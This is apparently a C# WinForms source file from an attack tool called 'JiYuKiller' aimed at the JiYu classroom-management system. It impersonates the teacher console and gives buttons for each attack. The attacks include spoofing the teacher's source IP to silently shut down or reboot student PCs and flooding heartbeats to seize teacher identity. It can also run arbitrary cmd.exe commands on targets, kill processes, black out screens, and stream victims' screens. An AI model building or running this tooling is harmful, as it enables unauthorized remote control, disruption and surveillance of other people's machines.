using System.Net;
using JiYuKiller.Core.JiYu;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TextBox _teacherIpBox = null!;
    private TextBox _jyTargetBox = null!;
    private FakeTeacherServer? _jy;
    private CancellationTokenSource? _jyAnnounceCts;
    private bool _jyOoncFlood;
    private ListView _jyStudentList = null!;
    private Dictionary<string, RemoteViewForm> _jyViews = new();
    private readonly List<JiYuScreenStream> _jyStreams = new();

    private TabPage BuildJiYuTab()
    {
        var page = new TabPage("④ 极域控制台");
        var top = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        top.Controls.Add(new Label { Text = "伪装教师IP：", AutoSize = true, Padding = new Padding(0, 5, 0, 0) });
        _teacherIpBox = new TextBox { Width = 130, PlaceholderText = "如 192.168.1.100" };
        top.Controls.Add(_teacherIpBox);
        top.Controls.Add(new Label { Text = "目标 IP（留空=选中/已发现全部）：", AutoSize = true, Padding = new Padding(8, 5, 0, 0) });
        _jyTargetBox = new TextBox { Width = 285, PlaceholderText = "如 192.168.110.150 或 192.168.110.150-160" };
        top.Controls.Add(_jyTargetBox);
        var btnStart = Btn2("启动假教师端(4705/5512)");
        var btnStop = Btn2("停止");
        var btnInfo = Btn2("请求学生信息");
        var btnOonc = new CheckBox { Text = "抢教师身份（OONC 心跳洪泛）", AutoSize = true, Padding = new Padding(6, 4, 0, 0) };
        top.Controls.AddRange(new Control[] { btnStart, btnStop, btnInfo, btnOonc });

        var cmdBar = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        var btnPower = Btn2("关机"); var btnReboot = Btn2("重启");
        var btnLock = Btn2("锁屏"); var btnUnlock = Btn2("解锁");
        var btnBlack = Btn2("黑屏"); var btnRestoreScreen = Btn2("恢复屏幕");
        var btnMsg = Btn2("广播仿真消息"); var btnCmd = Btn2("执行命令");
        var btnView = Btn2("开启屏幕监控"); var btnCloseApps = Btn2("关闭应用");
        var btnExit = Btn2("退出学生端");
        cmdBar.Controls.AddRange(new Control[] { btnPower, btnReboot, btnLock, btnUnlock, btnBlack, btnRestoreScreen, btnMsg, btnCmd, btnView, btnCloseApps, btnExit });

        var messBar = new FlowLayoutPanel { Dock = DockStyle.Top, AutoSize = true, Padding = new Padding(6) };
        var btnWin = Btn2("窗口列表"); var btnProc = Btn2("进程列表");
        var btnKill = Btn2("杀进程(pid)"); var btnCloseWin = Btn2("关窗口(hwnd)");
        // 静默关机：不接触对方机器、不落文件，只伪造教师源 IP 发 UDP 指令
        var btnSilent = Btn2("▲ 静默关机(冒充教师IP)");
        var btnSilentReboot = Btn2("静默重启");
        var btnSniffTeacher = Btn2("被动嗅探教师机IP(15s)");
        messBar.Controls.AddRange(new Control[] { btnWin, btnProc, btnKill, btnCloseWin, btnSniffTeacher, btnSilent, btnSilentReboot });

        _jyStudentList = new ListView { Dock = DockStyle.Fill, View = View.Details, FullRowSelect = true, Font = new Font("Consolas", 9.5F) };
        _jyStudentList.Columns.Add("IP", 130); _jyStudentList.Columns.Add("事件", 90);
        _jyStudentList.Columns.Add("计算机名", 140); _jyStudentList.Columns.Add("用户", 120);
        _jyStudentList.Columns.Add("MAC", 150); _jyStudentList.Columns.Add("OS", 180);
        _jyStudentList.Columns.Add("首次发现", 140);

        page.Controls.Add(_jyStudentList);
        page.Controls.Add(messBar);
        page.Controls.Add(cmdBar);
        page.Controls.Add(top);

        btnStart.Click += (s, e) => StartJiYu();
        btnStop.Click += (s, e) => StopJiYu();
        btnInfo.Click += (s, e) => RequestInfo();
        btnOonc.CheckedChanged += (s, e) =>
        {
            _jyOoncFlood = btnOonc.Checked;
            Log(_jyOoncFlood ? "已开启 OONC 心跳洪泛（抢教师身份）" : "已关闭 OONC 心跳洪泛");
        };

        btnPower.Click += (s, e) => BulkCmd(JiYuPacket.CmdShutdown, "关机");
        btnReboot.Click += (s, e) => BulkCmd(JiYuPacket.CmdRestart, "重启");
        btnLock.Click += (s, e) => BulkCmd(JiYuPacket.CmdLockScreen, "锁屏");
        btnUnlock.Click += (s, e) => BulkCmd(JiYuPacket.CmdUnlockScreen, "解锁");
        btnCloseApps.Click += (s, e) => BulkCmd(JiYuPacket.CmdCloseApps, "关闭应用");
        btnExit.Click += (s, e) => BulkCmd(JiYuPacket.CmdExitStudent, "退出学生端");
        btnMsg.Click += (s, e) => BulkMessage();
        btnCmd.Click += (s, e) => BulkRemoteRun();
        btnBlack.Click += (s, e) => BulkBlack(true);
        btnRestoreScreen.Click += (s, e) => BulkBlack(false);
        btnView.Click += (s, e) => StartView();
        btnWin.Click += (s, e) => RequestLists(JiYuPacket.ReportWindows, "窗口");
        btnProc.Click += (s, e) => RequestLists(JiYuPacket.ReportProcesses, "进程");
        btnSniffTeacher.Click += async (s, e) => await SniffTeacherAsync();
        btnSilent.Click += async (s, e) => await SilentShutdownAsync(reboot: false);
        btnSilentReboot.Click += async (s, e) => await SilentShutdownAsync(reboot: true);
        btnKill.Click += (s, e) => KillByPid();
        btnCloseWin.Click += (s, e) => CloseByHwnd();
        return page;
    }

    private void RequestLists(uint rtype, string label)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        if (rtype == JiYuPacket.ReportWindows) _jy.RequestWindows(ips);
        else _jy.RequestProcesses(ips);
        Log($"已向 {ips.Count} 台请求{label}列表（分片回复会记录到各学生）");
        _ = Task.Run(async () =>
        {
            await Task.Delay(2500);
            Ui(() =>
            {
                foreach (var ip in ips)
                {
                    if (!_jy.Students.TryGetValue(ip, out var rec)) continue;
                    var list = rtype == JiYuPacket.ReportWindows ? rec.Windows : rec.Processes;
                    Log($"[{ip}] {label}列表 {list.Count} 项:");
                    foreach (var (id, name) in list.Take(60))
                        Log($"   {(rtype == JiYuPacket.ReportWindows ? $"hwnd=0x{id:X8}" : $"pid={id}")}  {name}");
                }
            });
        });
    }

    /// <summary>被动嗅探教师机 IP：不发任何包，只听 4705 上的 OONC 心跳。</summary>
    private async Task SniffTeacherAsync()
    {
        Log("开始被动侦听 4705（15 秒），不会发出任何包…");
        try
        {
            var r = await SilentAttack.FindTeacherAsync(15, Log);
            foreach (var ip in r.Teachers)
            {
                if (_teacherIpBox.Text.Trim().Length == 0) _teacherIpBox.Text = ip;
                Log($"[嗅探] 教师机候选：{ip}");
            }
            foreach (var ip in r.Students) Log($"[嗅探] 学生机心跳：{ip}");
            if (r.Teachers.Count == 0) Log("[嗅探] 未发现教师机心跳（可能教师端未运行，或 4705 被本机假教师端占用）" + (r.Note.Length > 0 ? $"：{r.Note}" : ""));
        }
        catch (Exception ex) { Log("嗅探失败：" + ex.Message); }
    }

    /// <summary>静默关机：不接触对方机器，冒充教师源 IP 直接下发关机/重启。</summary>
    private async Task SilentShutdownAsync(bool reboot)
    {
        string teacherIp = _teacherIpBox.Text.Trim();
        if (teacherIp.Length == 0) { Log("请先填入教师机 IP（可点「被动嗅探教师机IP」自动获取）"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) { Log("没有目标：先启动假教师端收集学生，或在扫描页标记学生"); return; }

        Log($"== 静默{(reboot ? "重启" : "关机")}：冒充教师 {teacherIp} → {ips.Count} 台（不落文件、不装任何东西）==");
        var rc = await Task.Run(() => SilentAttack.ShutdownAll(teacherIp, ips, reboot, spoof: true, countdownSec: 5, log: Log));
        int ok = rc.Values.Count(v => v == 0);
        Log($"== 已发出 {ok}/{ips.Count} 条指令 ==");
        foreach (var kv in rc.Where(k => k.Value != 0)) Log($"   {kv.Key} 发送失败 rc={kv.Value}");
        if (ok == 0) Log("提示：伪造源 IP 需要「以管理员身份运行」；普通权限下只能在本机持有该 IP 时发送。");
    }

    private void KillByPid()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var pidText = PromptText("杀进程", "输入要结束的进程 pid（先点「进程列表」查询）：");
        if (!uint.TryParse(pidText?.Trim(), out var pid)) { Log("pid 无效"); return; }
        foreach (var ip in ips) _jy.KillProcess(ip, pid);
        Log($"已向 {ips.Count} 台发送杀进程 pid={pid}（fire-and-forget，无确认）");
    }

    private void CloseByHwnd()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var hwndText = PromptText("关窗口", "输入窗口句柄 hwnd（十六进制，先点「窗口列表」查询）：");
        if (!uint.TryParse(hwndText?.Trim().Replace("0x", ""), System.Globalization.NumberStyles.HexNumber, null, out var hwnd)) { Log("hwnd 无效"); return; }
        foreach (var ip in ips) _jy.CloseWindow(ip, hwnd);
        Log($"已向 {ips.Count} 台发送关窗口 hwnd=0x{hwnd:X8}");
    }

    private void StartJiYu()
    {
        var configured = _teacherIpBox.Text.Trim();
        if (configured.Length > 0 && !JiYuTargetList.TryIPv4(configured, out _))
        {
            Log($"启动失败：伪装教师 IP「{configured}」不是有效的 IPv4 地址。");
            return;
        }
        StopJiYu();
        _jy = new FakeTeacherServer { TeacherIp = _teacherIpBox.Text.Trim() };
        _jy.OnLog += Log;
        _jy.OnDiscovery += (ip, why) => Ui(() =>
        {
            if (!_jy.Students.TryGetValue(ip, out var rec)) return;
            var existing = _jyStudentList.Items.Cast<ListViewItem>().FirstOrDefault(x => x.Text == ip);
            if (existing == null)
            {
                var item = new ListViewItem(ip);
                item.SubItems.Add(why); item.SubItems.Add(""); item.SubItems.Add("");
                item.SubItems.Add(""); item.SubItems.Add(""); item.SubItems.Add(rec.FirstSeen.ToString("HH:mm:ss"));
                _jyStudentList.Items.Add(item);
            }
            else existing.SubItems[1].Text = why;
        });
        try
        {
            _jy.Start();
            _jyAnnounceCts = new CancellationTokenSource();
            _ = Task.Run(async () =>
            {
                uint seq = 0;
                while (!_jyAnnounceCts.IsCancellationRequested)
                {
                    if (_jyOoncFlood)
                        await _jy.AnnounceAsync(++seq, _jyAnnounceCts.Token);
                    else
                        await Task.Delay(1500, _jyAnnounceCts.Token);
                }
            });
            Log($"假教师端已启动（组播 224.50.50.42:4705，会话 225.2.2.1:5512）");
        }
        catch (Exception ex) { Log($"启动失败（需管理员权限或端口被占）：{ex.Message}"); }
    }

    private void StopJiYu()
    {
        _jyAnnounceCts?.Cancel();
        _jyAnnounceCts = null;
        _jy?.Dispose();
        _jy = null;
        foreach (var s in _jyStreams) s.Dispose();
        _jyStreams.Clear();
        foreach (var v in _jyViews.Values) v.Close();
        _jyViews.Clear();
        Log("假教师端已停止");
    }

    private List<string> SelectedJY()
    {
        var spec = _jyTargetBox.Text.Trim();
        if (spec.Length > 0 && !JiYuTargetList.IsAllAlias(spec))
        {
            string exclude = _jy?.ConfiguredTeacherIp ?? _teacherIpBox.Text.Trim();
            if (!JiYuTargetList.TryParse(spec, exclude, out var explicitIps, out var err))
            {
                Log($"目标 IP 无效：{err}");
                return new List<string>();
            }
            Log($"[目标] 指定 {explicitIps.Count} 台：{TargetPreview(explicitIps)}");
            return explicitIps;
        }
        var selected = _jyStudentList.SelectedItems.Cast<ListViewItem>().Select(x => x.Text).ToList();
        var list = selected.Count > 0 ? selected : (_jy != null ? _jy.Students.Keys.ToList() : new List<string>());
        if (list.Count == 0) Log("目标为空：等待学生上线并选中行，或在「目标 IP」填具体地址 / 末段范围。");
        else Log($"[目标] {(selected.Count > 0 ? "选中" : "已发现全部")} {list.Count} 台：{TargetPreview(list)}");
        return list;
    }

    private static string TargetPreview(List<string> ips)
        => ips.Count <= 12 ? string.Join(",", ips) : string.Join(",", ips.Take(12)) + $" …（共 {ips.Count} 台）";

    private int ReportSent(string label, int targets, int sent, string extra = "")
    {
        Log($"已向 {targets} 台发送「{label}」：{sent} 条已交给网卡，{targets - sent} 条发送失败。{extra}");
        if (sent > 0) Log("提示：这是 UDP 单向下发，只表示报文已发出，不代表目标已执行或已收到；执行结果请在目标机核对。");
        return sent;
    }

    private void BulkCmd(uint cmdId, string label)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        if (cmdId == JiYuPacket.CmdShutdown || cmdId == JiYuPacket.CmdRestart)
        {
            bool reboot = cmdId == JiYuPacket.CmdRestart;
            try
            {
                int sent = _jy.SendPowerBulk(ips, cmdId, 5, reboot ? "教师将重启您的计算机" : "教师将关闭您的计算机", force: true);
                ReportSent(label, ips.Count, sent, " 使用 DMOC 电源模板，倒计时 5 秒。");
            }
            catch (Exception ex) { Log($"{label}发送失败：{ex.Message}"); }
            return;
        }
        _jy.SendCommandBulk(ips, cmdId);
        Log($"已尝试向 {ips.Count} 台发送「{label}」指令（COMD cmdId=0x{cmdId:X}；目标版本兼容性未在本轮逐一验证）。");
    }

    private void BulkMessage()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var text = PromptText("发送消息", "要广播的消息内容：");
        if (string.IsNullOrEmpty(text)) return;
        try
        {
            int sent = _jy.SendMessageBulk(ips, text);
            ReportSent("极域仿真消息", ips.Count, sent, $" 内容「{text}」走 DMOC BuildMessage（非教师机代理的自绘窗口）。");
        }
        catch (Exception ex) { Log($"发送消息失败：{ex.Message}"); }
    }

    private void BulkRemoteRun()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        var cmd = PromptText("执行命令（假教师端）", "由目标机 cmd.exe /c 执行的命令（无需自行加 cmd /c；支持 <WindowsDir> 等宏）：", "whoami /all");
        if (string.IsNullOrEmpty(cmd)) return;
        // 真实教师端 RemoteCmd.ini 里就是用宏写的命令，这里同样支持展开
        var expanded = CommandMacros.Expand(cmd);
        if (!string.Equals(expanded, cmd, StringComparison.Ordinal)) Log($"宏展开：{cmd} → {expanded}");
        try
        {
            int sent = _jy.SendRemoteCommandBulk(ips, expanded);
            ReportSent("远程命令", ips.Count, sent, $" 命令行：{expanded}（DMOC cmdId=0x0F，cmd.exe /c，无回显，同机约 20 秒节流）。");
        }
        catch (Exception ex) { Log($"执行命令发送失败：{ex.Message}"); }
    }

    private void BulkBlack(bool start)
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        _jy.BlackScreenBulk(ips, start);
        Log($"已向 {ips.Count} 台发送{(start ? "黑屏" : "恢复屏幕")}指令");
    }

    private void RequestInfo()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        var ips = SelectedJY();
        if (ips.Count == 0) return;
        _jy.RequestStudentInfo(ips);
        Log($"已请求 {ips.Count} 台上报信息");
        // 收到 MESS 信息后更新列表
        _jy.OnDiscovery += (ip, why) => Ui(() =>
        {
            if (!_jy.Students.TryGetValue(ip, out var rec)) return;
            var item = _jyStudentList.Items.Cast<ListViewItem>().FirstOrDefault(x => x.Text == ip);
            if (item == null) return;
            item.SubItems[2].Text = rec.ComputerName;
            item.SubItems[3].Text = rec.UserName;
            item.SubItems[4].Text = rec.Mac;
            item.SubItems[5].Text = rec.OsName;
            item.SubItems[1].Text = why;
        });
    }

    private void StartView()
    {
        if (_jy == null) { Log("请先启动假教师端"); return; }
        foreach (var ip in SelectedJY())
        {
            // 同机自测（观看端与被观看端是同一块网卡）时，学生端会忽略源 IP==自身 IP 的 feature8；
            // 可用环境变量 JYK_VIEW_LOCAL_IP 指定本机另一地址（例如网卡上附加的别名 IP）作为观看端源地址。
            var localOverride = Environment.GetEnvironmentVariable("JYK_VIEW_LOCAL_IP");
            if (JiYuScreenStream.IsLocalAddress(ip) && string.IsNullOrWhiteSpace(localOverride))
            {
                // 真机实测结论：目标 == 本机网卡 IP 时 StudentMain 不会推流（源 IP 与目标相同），30 秒后主动断开。
                // v3.4.1 起本机自看自动改用本机桌面采集；观看其它机器仍走完整 UMSP（feature8 + SHCO + TKPC 重组 + H.264 解码）。
                var localView = new RemoteViewForm($"{ip} 屏幕（本机预览）", null);
                _jyViews[ip] = localView;
                var cts = new CancellationTokenSource();
                localView.Log($"检测到 {ip} 是本机 IP：StudentMain 会忽略源 IP==目标 IP 的 UMSP feature 8 观看请求。");
                localView.Log("已自动切换为本机桌面画面（GDI 采集，约 5 帧/秒）。跨机器观看请选择其它学生的 IP，会走真实 UMSP 流（4806 + H.264 / Media Foundation）。");
                localView.FormClosed += (s, e) => { try { cts.Cancel(); } catch { } };
                localView.Show();
                _ = Task.Run(() => LocalPreviewLoop(localView, cts.Token));
                Log($"已打开 {ip} 本机屏幕预览");
                continue;
            }
            var stream = new JiYuScreenStream(ip);
            if (!string.IsNullOrWhiteSpace(localOverride)) stream.LocalIp = localOverride!.Trim();
            _jyStreams.Add(stream);
            var view = new RemoteViewForm($"{ip} 屏幕（UMSP 4806）", null);
            _jyViews[ip] = view;
            stream.OnJpegFrame += jpg => view.ShowJpeg(jpg);
            stream.OnH264Frame += h264 => view.ShowH264(h264);
            stream.OnLog += view.Log;
            _ = Task.Run(async () =>
            {
                if (await stream.ConnectAsync()) view.Log("已连接 4806，等待屏幕帧…");
                else view.Log("连接 4806 失败（目标可能未开监控通道）");
            });
            view.Show();
            Log($"已请求 {ip} 屏幕（UMSP）");
        }
    }

    /// <summary>本机屏幕回环预览（仅用于目标是本机 IP 的场景）。</summary>
    internal static void LocalPreviewLoop(RemoteViewForm view, CancellationToken ct)
    {
        int errors = 0; long frames = 0;
        while (!ct.IsCancellationRequested)
        {
            try
            {
                var b = SystemInformation.VirtualScreen;
                if (b.Width <= 0 || b.Height <= 0) b = new Rectangle(0, 0, 1024, 768);
                var bmp = new Bitmap(b.Width, b.Height, System.Drawing.Imaging.PixelFormat.Format32bppArgb);
                using (var g = Graphics.FromImage(bmp))
                    g.CopyFromScreen(b.Left, b.Top, 0, 0, b.Size, CopyPixelOperation.SourceCopy);
                view.ShowBitmap(bmp);
                if (++frames == 1) view.Log($"本机桌面采集出图：{b.Width}x{b.Height}");
                errors = 0;
            }
            catch (Exception ex)
            {
                if (++errors <= 2) view.Log("本机画面采集失败：" + ex.Message);
            }
            try { ct.WaitHandle.WaitOne(200); } catch { break; }
        }
    }

    private static string? PromptText(string title, string label, string def = "")
    {
        using var dlg = new Form { Text = title, Width = 480, Height = 220, StartPosition = FormStartPosition.CenterParent, FormBorderStyle = FormBorderStyle.FixedDialog, MaximizeBox = false, MinimizeBox = false };
        var lbl = new Label { Text = label, Left = 12, Top = 12, AutoSize = true };
        var box = new TextBox { Left = 12, Top = 36, Width = 440, Height = 80, Multiline = true, Text = def };
        var ok = new Button { Text = "确定", DialogResult = DialogResult.OK, Left = 290, Top = 140 };
        var cancel = new Button { Text = "取消", DialogResult = DialogResult.Cancel, Left = 370, Top = 140 };
        dlg.Controls.AddRange(new Control[] { lbl, box, ok, cancel });
        dlg.AcceptButton = ok; dlg.CancelButton = cancel;
        return dlg.ShowDialog() == DialogResult.OK ? box.Text : null;
    }
}
